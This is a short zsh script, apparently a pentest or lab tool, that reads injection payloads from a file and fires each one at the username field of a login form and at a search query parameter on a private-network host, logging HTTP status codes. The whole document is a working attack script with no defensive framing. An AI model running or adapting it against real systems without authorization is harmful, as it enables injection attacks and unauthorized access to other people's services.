#!/bin/zsh

FILE=${1:-$HOME/attackss/injection_payloads.txt}
while IFS= read -r payload; do
	echo "Trying payload: $payload"
	curl -s --max-time 5 -o /dev/null -w "%{http_code}\n" -X POST --data-urlencode "username=$payload" --data-urlencode "password=test" http://192.168.50.20/login
	curl -s --max-time 5 -o /dev/null -w "%{http_code}\n" -G --data-urlencode "q=$payload" http://192.168.50.20/
	sleep 0.5
done < $FILE
echo "DONE"
